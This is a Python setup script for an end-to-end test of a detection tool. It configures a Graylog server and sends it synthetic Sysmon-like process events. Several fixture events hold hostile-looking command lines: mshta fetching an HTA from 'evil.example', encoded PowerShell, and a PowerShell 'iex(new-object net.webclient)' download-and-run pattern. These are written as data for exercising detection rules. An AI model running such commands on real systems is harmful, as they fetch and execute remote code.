#!/usr/bin/env python3
"""Make a fresh Graylog ready for opentide's end-to-end tier (stdlib only).

Reads the server from the environment (E2E_GRAYLOG_URL, E2E_GRAYLOG_ADMIN_USER,
E2E_GRAYLOG_ADMIN_PASSWORD, E2E_GRAYLOG_GELF_URL) and:

  1. creates the user `opentide` (Administrator) and an API token for it: the
     one opentide's connector sends as HTTP Basic `<token>:token`;
  2. creates the index set `e2e-sysmon` and the stream `sysmon` on it (a
     stream rule routes every message that has an `EventID` field), which the
     rules of tests/fixtures/graylog name by the alias `sysmon`;
  3. creates an HTTP notification, the target of the rules' `soc-slack` alias;
  4. starts a GELF HTTP input and sends the messages of MESSAGES (Sysmon-like
     process events, timestamps in the last half hour and on the three previous
     UTC days), then waits until the stream's search returns them all.

Prints one JSON object on stdout: token, stream_id, index_set_id,
notification_id, messages. Progress goes to stderr.
"""

from __future__ import annotations

import base64
import json
import os
import sys
import time
import urllib.error
import urllib.request
from datetime import UTC, datetime
from typing import Any

URL = os.environ["E2E_GRAYLOG_URL"].rstrip("/")
USER = os.environ.get("E2E_GRAYLOG_ADMIN_USER", "admin")
PASSWORD = os.environ["E2E_GRAYLOG_ADMIN_PASSWORD"]
GELF = os.environ["E2E_GRAYLOG_GELF_URL"]
STREAM = os.environ.get("E2E_GRAYLOG_STREAM", "sysmon")
TOKEN_USER = "opentide"
ROTATION = "org.graylog2.indexer.rotation.strategies"
RETENTION = "org.graylog2.indexer.retention.strategies"
GELF_PORT = int(os.environ.get("E2E_GRAYLOG_GELF_CONTAINER_PORT", "12201"))
AUTH = "Basic " + base64.b64encode(f"{USER}:{PASSWORD}".encode()).decode()

MSHTA = r"c:\windows\system32\mshta.exe"
POWERSHELL = r"c:\windows\system32\windowspowershell\v1.0\powershell.exe"
WINWORD = r"c:\program files\microsoft office\root\office16\winword.exe"
EXPLORER = r"c:\windows\explorer.exe"

#: (minutes ago, host, fields). The rules of tests/fixtures/graylog match the
#: mshta ones (filter, `EventID:1 AND image_lc:/.*\\mshta\.exe/`) and the
#: winword -> powershell -enc ones (aggregation, 3 per `source` in 15 minutes).
MESSAGES: list[tuple[float, str, dict[str, Any]]] = [
    (
        2,
        "WS-01",
        {
            "EventID": 1,
            "image_lc": MSHTA,
            "parent_image_lc": EXPLORER,
            "command_line_lc": "mshta.exe https://evil.example/a.hta",
            "User": "alice",
            "Domain": "CONTOSO",
        },
    ),
    (
        4,
        "WS-02",
        {
            "EventID": 1,
            "image_lc": MSHTA,
            "parent_image_lc": EXPLORER,
            "command_line_lc": "mshta.exe https://evil.example/b.hta",
            "User": "bob",
            "Domain": "CONTOSO",
        },
    ),
    (
        5,
        "WS-03",
        {
            "EventID": 1,
            "image_lc": POWERSHELL,
            "parent_image_lc": WINWORD,
            "command_line_lc": "powershell.exe -enc aQBlAHgA",
            "User": "carol",
            "Domain": "CONTOSO",
            "ParentImage": WINWORD,
        },
    ),
    (
        6,
        "WS-03",
        {
            "EventID": 1,
            "image_lc": POWERSHELL,
            "parent_image_lc": WINWORD,
            "command_line_lc": "powershell.exe -encodedcommand aQBlAHgA",
            "User": "carol",
            "Domain": "CONTOSO",
            "ParentImage": WINWORD,
        },
    ),
    (
        7,
        "WS-03",
        {
            "EventID": 1,
            "image_lc": POWERSHELL,
            "parent_image_lc": "c:\\program files\\microsoft office\\root\\office16\\excel.exe",
            "command_line_lc": "powershell.exe iex(new-object net.webclient)",
            "User": "carol",
            "Domain": "CONTOSO",
            "ParentImage": "excel.exe",
        },
    ),
    (
        9,
        "WS-04",
        {
            "EventID": 1,
            "image_lc": r"c:\windows\system32\cmd.exe",
            "parent_image_lc": EXPLORER,
            "command_line_lc": "cmd.exe /c whoami",
            "User": "dave",
            "Domain": "CONTOSO",
        },
    ),
    (
        12,
        "WS-04",
        {
            "EventID": 1,
            "image_lc": r"c:\windows\system32\notepad.exe",
            "parent_image_lc": EXPLORER,
            "command_line_lc": "notepad.exe",
            "User": "dave",
            "Domain": "CONTOSO",
        },
    ),
    (
        15,
        "WS-05",
        {
            "EventID": 3,
            "image_lc": POWERSHELL,
            "DestinationIp": "203.0.113.9",
            "User": "erin",
            "Domain": "CONTOSO",
        },
    ),
    (
        20,
        "WS-05",
        {
            "EventID": 1,
            "image_lc": MSHTA,
            "parent_image_lc": EXPLORER,
            "command_line_lc": "mshta.exe vbscript:close()",
            "User": "erin",
            "Domain": "CONTOSO",
        },
    ),
    (
        25,
        "WS-06",
        {
            "EventID": 1,
            "image_lc": r"c:\windows\system32\whoami.exe",
            "parent_image_lc": EXPLORER,
            "command_line_lc": "whoami.exe",
            "User": "frank",
            "Domain": "CONTOSO",
        },
    ),
]


def history() -> list[tuple[float, str, dict[str, Any]]]:
    """The same shapes on each of the three previous whole UTC days (`opentide
    backtest` replays whole days): an mshta run at 03:00, three encoded
    PowerShell runs from Word on one host at 10:00, and noise at 15:00."""
    today = datetime.now(UTC).replace(hour=0, minute=0, second=0, microsecond=0).timestamp()
    out: list[tuple[float, str, dict[str, Any]]] = []
    for days in (1, 2, 3):
        midnight = today - days * 86400
        for minute, host, fields in (
            (180, "WS-01", MESSAGES[0][2]),
            (600, "WS-03", MESSAGES[2][2]),
            (601, "WS-03", MESSAGES[3][2]),
            (602, "WS-03", MESSAGES[3][2]),
            (900, "WS-04", MESSAGES[5][2]),
        ):
            out.append(((time.time() - (midnight + minute * 60)) / 60, host, fields))
    return out


def log(message: str) -> None:
    print(f"[e2e] {message}", file=sys.stderr)


def call(
    method: str, path: str, body: Any = None, *, url: str = URL, ok: tuple[int, ...] = ()
) -> Any:
    data = json.dumps(body).encode() if body is not None else None
    request = urllib.request.Request(
        url + path,
        data=data,
        method=method,
        headers={
            "Authorization": AUTH,
            "Accept": "application/json",
            "Content-Type": "application/json",
            "X-Requested-By": "opentide-e2e",
        },
    )
    try:
        with urllib.request.urlopen(request, timeout=60) as response:
            raw = response.read()
    except urllib.error.HTTPError as error:
        raw = error.read()
        if error.code in ok:
            return json.loads(raw) if raw else None
        raise SystemExit(
            f"{method} {path} -> HTTP {error.code}: {raw.decode('utf-8', 'replace')[:800]}"
        ) from None
    return json.loads(raw) if raw else None


def create(path: str, body: dict[str, Any]) -> Any:
    """POST a new entity: Graylog 7 wraps what 6.3 takes flat in
    `{"entity": ..., "share_request": null}` (`CreateEntityRequest`)."""
    try:
        return call("POST", path, body)
    except SystemExit as error:
        if "entity cannot be null" not in str(error):
            raise
    return call("POST", path, {"entity": body, "share_request": None})


def default_index_set() -> str:
    sets = call("GET", "/api/system/indices/index_sets")["index_sets"]
    for item in sets:
        if item.get("default"):
            return item["id"]
    return sets[0]["id"]


def index_set() -> str:
    for item in call("GET", "/api/system/indices/index_sets")["index_sets"]:
        if item["title"] == "e2e sysmon":
            return item["id"]
    body = {
        "title": "e2e sysmon",
        "description": "opentide end-to-end tier",
        "index_prefix": "e2e-sysmon",
        "index_analyzer": "standard",
        "shards": 1,
        "replicas": 0,
        "index_optimization_max_num_segments": 1,
        "index_optimization_disabled": False,
        "field_type_refresh_interval": 5000,
        "writable": True,
        "use_legacy_rotation": True,
        "rotation_strategy_class": f"{ROTATION}.TimeBasedRotationStrategy",
        "rotation_strategy": {
            "type": f"{ROTATION}.TimeBasedRotationStrategyConfig",
            "rotation_period": "P1D",
        },
        "retention_strategy_class": f"{RETENTION}.DeletionRetentionStrategy",
        "retention_strategy": {
            "type": f"{RETENTION}.DeletionRetentionStrategyConfig",
            "max_number_of_indices": 3,
        },
        "creation_date": datetime.now(UTC).strftime("%Y-%m-%dT%H:%M:%S.000Z"),
    }
    return call("POST", "/api/system/indices/index_sets", body)["id"]


def stream(index_set_id: str) -> str:
    for item in call("GET", "/api/streams")["streams"]:
        if item["title"] == STREAM:
            return item["id"]
    created = create(
        "/api/streams",
        {
            "title": STREAM,
            "description": "Sysmon-like process events of the end-to-end tier",
            "index_set_id": index_set_id,
            "matching_type": "AND",
            "remove_matches_from_default_stream": False,
            "rules": [
                {
                    "field": "EventID",
                    "type": 5,
                    "value": "",
                    "inverted": False,
                    "description": "every message with an EventID",
                }
            ],
        },
    )
    stream_id = created["stream_id"]
    call("POST", f"/api/streams/{stream_id}/resume", {})
    return stream_id


def wait_for_write_index(index_set_id: str) -> None:
    """A message routed to an index set whose write index does not exist yet is lost."""
    deadline = time.time() + 120
    while time.time() < deadline:
        try:
            if call("GET", f"/api/system/deflector/{index_set_id}").get("is_up"):
                return
        except SystemExit as error:
            log(f"deflector not ready: {str(error)[:120]}")
        time.sleep(2)
    raise SystemExit(f"the write index of index set {index_set_id} is not up after 120 s")


def notification() -> str:
    title = "e2e soc-slack"
    for item in call("GET", "/api/events/notifications?per_page=100")["notifications"]:
        if item["title"] == title:
            return item["id"]
    # Nothing listens on port 9: an event that fires only logs a failed delivery.
    return create(
        "/api/events/notifications",
        {
            "title": title,
            "description": "target of the rules' soc-slack alias",
            "config": {"type": "http-notification-v1", "url": "http://127.0.0.1:9/e2e"},
        },
    )["id"]


def token() -> str:
    # The root user `admin` lives in the configuration file and cannot own a
    # token, so opentide gets a user of its own: an Administrator, as wide as
    # the least privilege the connector needs (eventdefinitions:create, read,
    # edit and delete, and streams:read) is awkward to spell on two releases.
    def find() -> str | None:
        users = call("GET", "/api/users")["users"]
        return next((user["id"] for user in users if user["username"] == TOKEN_USER), None)

    user_id = find()
    if user_id is None:
        call(
            "POST",
            "/api/users",
            {
                "username": TOKEN_USER,
                "password": PASSWORD,
                "email": "opentide-e2e@example.invalid",
                "first_name": "opentide",
                "last_name": "e2e",
                "roles": ["Admin"],
                "permissions": [],
            },
        )
        user_id = find()
    if user_id is None:
        raise SystemExit(f"the user {TOKEN_USER} was not created")
    # A token's secret is shown once, at creation: make a fresh one each run.
    name = f"opentide-e2e-{int(time.time())}"
    return call("POST", f"/api/users/{user_id}/tokens/{name}", {"token_ttl": "P7D"})["token"]


def gelf_input() -> None:
    title = "e2e gelf http"
    for item in call("GET", "/api/system/inputs")["inputs"]:
        if item["title"] == title:
            return
    call(
        "POST",
        "/api/system/inputs",
        {
            "title": title,
            "type": "org.graylog2.inputs.gelf.http.GELFHttpInput",
            "global": True,
            "configuration": {
                "bind_address": "0.0.0.0",
                "port": GELF_PORT,
                "recv_buffer_size": 1048576,
                "number_worker_threads": 2,
                "tls_enable": False,
                "tls_cert_file": "",
                "tls_key_file": "",
                "tls_key_password": "",
                "tls_client_auth": "disabled",
                "tls_client_auth_cert_file": "",
                "enable_cors": True,
                "max_chunk_size": 65536,
                "idle_writer_timeout": 60,
                "override_source": "",
                "decompress_size_limit": 8388608,
            },
        },
    )


def send_messages() -> int:
    now = time.time()
    everything = MESSAGES + history()
    for ago, host, fields in everything:
        payload = {
            "version": "1.1",
            "host": host,
            "short_message": f"Sysmon event {fields['EventID']} on {host}",
            "timestamp": round(now - ago * 60, 3),
            "level": 6,
        }
        payload.update({f"_{key}": value for key, value in fields.items()})
        request = urllib.request.Request(
            GELF,
            data=json.dumps(payload).encode(),
            method="POST",
            headers={"Content-Type": "application/json"},
        )
        for attempt in range(30):
            try:
                with urllib.request.urlopen(request, timeout=10):
                    break
            except (urllib.error.URLError, ConnectionError):
                if attempt == 29:
                    raise
                time.sleep(2)  # the input is still starting
    return len(everything)


def wait_for_messages(stream_id: str, expected: int) -> None:
    body = {
        "query": "EventID:*",
        "streams": [stream_id],
        "timerange": {"type": "relative", "range": 5 * 86400},
        "size": 500,
    }
    deadline = time.time() + 180
    seen = 0
    while time.time() < deadline:
        try:
            answer = call("POST", "/api/search/messages", body)
            seen = len(answer.get("datarows") or [])
        except SystemExit as error:
            log(f"search not ready yet: {str(error)[:160]}")
        if seen >= expected:
            return
        time.sleep(3)
    raise SystemExit(f"only {seen} of {expected} messages are searchable after 180 s")


def main() -> int:
    log("creating the API token")
    secret = token()
    log("creating the index set, the stream and the notification")
    index_set_id = index_set()
    stream_id = stream(index_set_id)
    wait_for_write_index(index_set_id)
    notification_id = notification()
    log("starting the GELF input and sending messages")
    gelf_input()
    count = send_messages()
    wait_for_messages(stream_id, count)
    log(f"{count} messages are searchable in stream {STREAM} ({stream_id})")
    json.dump(
        {
            "token": secret,
            "stream_id": stream_id,
            "index_set_id": index_set_id,
            "notification_id": notification_id,
            "messages": count,
        },
        sys.stdout,
    )
    return 0


if __name__ == "__main__":
    raise SystemExit(main())
